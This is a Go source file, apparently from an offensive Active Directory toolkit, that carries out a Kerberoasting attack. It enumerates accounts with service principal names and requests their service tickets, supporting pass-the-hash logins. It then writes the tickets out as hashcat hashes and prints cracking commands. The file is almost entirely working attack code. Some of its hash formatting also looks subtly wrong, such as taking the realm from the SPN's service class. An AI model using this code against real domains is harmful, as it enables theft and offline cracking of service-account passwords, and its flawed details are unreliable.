package kerberos

import (
	"encoding/hex"
	"fmt"
	"strings"
	"time"

	"github.com/jcmturner/gokrb5/v8/client"
	"github.com/jcmturner/gokrb5/v8/config"
	"github.com/jcmturner/gokrb5/v8/iana/etypeID"
	"github.com/jcmturner/gokrb5/v8/messages"
	"github.com/stingrai-io/stingad/internal/auth"
	"github.com/stingrai-io/stingad/internal/output"
	"github.com/stingrai-io/stingad/pkg/models"
)

// Kerberoast performs the Kerberoasting attack
func Kerberoast() error {
	output.PrintHeader("Kerberoasting Attack")
	output.PrintInfo("Searching for users with SPNs...")

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("authentication context not initialized")
	}

	// Get users with SPNs
	users, err := ctx.GetUsersWithSPN()
	if err != nil {
		return fmt.Errorf("failed to enumerate users: %w", err)
	}

	if len(users) == 0 {
		output.PrintWarning("No users with SPNs found")
		return nil
	}

	output.PrintSuccess("Found %d user(s) with SPN(s)", len(users))

	// Request TGS tickets for each SPN
	var tickets []models.KerberosTicket

	for _, user := range users {
		output.PrintInfo("User: %s", user.SamAccountName)
		output.PrintVerbose("DN: %s", user.DistinguishedName)

		for _, spn := range user.ServicePrincipalNames {
			output.PrintVerbose("SPN: %s", spn)

			ticket, err := requestTGS(ctx, spn, user.SamAccountName)
			if err != nil {
				output.PrintError("Failed to request TGS for %s: %v", spn, err)
				continue
			}

			if ticket != nil {
				tickets = append(tickets, *ticket)
			}
		}

		fmt.Println()
	}

	if len(tickets) == 0 {
		output.PrintWarning("No TGS tickets were extracted")
		return nil
	}

	// Display results
	output.PrintHeader("TGS Hashes (Hashcat Format)")

	hashes := make([]string, 0, len(tickets))
	for _, ticket := range tickets {
		fmt.Println(ticket.Hash)
		hashes = append(hashes, ticket.Hash)
	}

	// Save to file
	filename := fmt.Sprintf("kerberoast_%s.txt", time.Now().Format("20060102_150405"))
	if err := output.SaveToFile(filename, hashes); err != nil {
		output.PrintError("Failed to save hashes: %v", err)
	}

	// Show cracking instructions
	showHashcatCommands(tickets)

	return nil
}

// requestTGS requests a TGS ticket for a given SPN
func requestTGS(ctx *auth.Context, spn string, username string) (*models.KerberosTicket, error) {
	// Create Kerberos client configuration
	krb5conf := config.New()
	krb5conf.LibDefaults.DefaultRealm = strings.ToUpper(ctx.Domain)
	krb5conf.Realms = []config.Realm{
		{
			Realm: strings.ToUpper(ctx.Domain),
			KDC:   []string{ctx.DomainController + ":88"},
		},
	}

	// Create Kerberos client (overpass-the-hash when ctx.Hash is set)
	cl, err := NewKrbClient(
		ctx.Username,
		strings.ToUpper(ctx.Domain),
		ctx.Password,
		ctx.Hash,
		krb5conf,
		client.DisablePAFXFAST(true),
	)
	if err != nil {
		return nil, fmt.Errorf("failed to create kerberos client: %w", err)
	}

	// Login to get TGT
	err = cl.Login()
	if err != nil {
		return nil, fmt.Errorf("failed to login: %w", err)
	}

	// Request TGS for the SPN
	tgs, key, err := cl.GetServiceTicket(spn)
	if err != nil {
		return nil, fmt.Errorf("failed to get service ticket: %w", err)
	}

	_ = key // We don't need the key, just the ticket

	// Extract the encrypted part for cracking
	ticket, err := extractTicketHash(tgs, username, spn)
	if err != nil {
		return nil, fmt.Errorf("failed to extract hash: %w", err)
	}

	output.PrintSuccess("Extracted TGS for %s", spn)
	return ticket, nil
}

// extractTicketHash extracts the hash in Hashcat format from a TGS ticket
func extractTicketHash(tgs messages.Ticket, username, spn string) (*models.KerberosTicket, error) {
	// Get encryption type
	etype := tgs.EncPart.EType

	// Get encrypted data
	encData := hex.EncodeToString(tgs.EncPart.Cipher)

	// Determine Hashcat mode
	var hashcatMode int
	var encType string

	switch etype {
	case etypeID.RC4_HMAC:
		hashcatMode = 13100
		encType = "RC4-HMAC"
	case etypeID.AES128_CTS_HMAC_SHA1_96:
		hashcatMode = 19600
		encType = "AES128"
	case etypeID.AES256_CTS_HMAC_SHA1_96:
		hashcatMode = 19700
		encType = "AES256"
	default:
		return nil, fmt.Errorf("unsupported encryption type: %d", etype)
	}

	// Build Hashcat format
	// Format: $krb5tgs$<etype>$*<username>$<realm>$<spn>*$<checksum>$<encrypted_data>
	realm := strings.ToUpper(strings.Split(spn, "/")[0])

	// For RC4, we need to extract checksum and data properly
	var hash string
	if etype == etypeID.RC4_HMAC {
		// RC4 format: $krb5tgs$23$*user$realm$spn*$checksum$encrypted
		if len(encData) < 32 {
			return nil, fmt.Errorf("encrypted data too short")
		}
		checksum := encData[:32]
		encrypted := encData[32:]
		hash = fmt.Sprintf("$krb5tgs$23$*%s$%s$%s*$%s$%s",
			username, realm, spn, checksum, encrypted)
	} else {
		// AES format
		hash = fmt.Sprintf("$krb5tgs$%d$*%s$%s$%s*$%s",
			etype, username, realm, spn, encData)
	}

	ticket := &models.KerberosTicket{
		Username:             username,
		ServicePrincipalName: spn,
		Hash:                 hash,
		EncryptionType:       encType,
		HashcatMode:          hashcatMode,
	}

	return ticket, nil
}

// showHashcatCommands displays cracking instructions
func showHashcatCommands(tickets []models.KerberosTicket) {
	output.PrintHeader("Hashcat Cracking Instructions")

	// Group by encryption type
	encTypes := make(map[string]int)
	for _, ticket := range tickets {
		encTypes[ticket.EncryptionType] = ticket.HashcatMode
	}

	for encType, mode := range encTypes {
		output.PrintInfo("%s hashes (mode %d):", encType, mode)
		fmt.Printf("  hashcat -m %d kerberoast_*.txt wordlist.txt\n\n", mode)
	}
}

// GetEncryptionTypeString returns a string representation of the encryption type
func GetEncryptionTypeString(etype int32) string {
	switch etype {
	case etypeID.RC4_HMAC:
		return "RC4-HMAC"
	case etypeID.AES128_CTS_HMAC_SHA1_96:
		return "AES128"
	case etypeID.AES256_CTS_HMAC_SHA1_96:
		return "AES256"
	default:
		return fmt.Sprintf("Unknown(%d)", etype)
	}
}

// RequestTGSForSPN is a helper function to request a single TGS
func RequestTGSForSPN(spn string) (*models.KerberosTicket, error) {
	ctx := auth.GetContext()
	if ctx == nil {
		return nil, fmt.Errorf("authentication context not initialized")
	}

	// Extract username from SPN if needed
	username := "unknown"
	return requestTGS(ctx, spn, username)
}
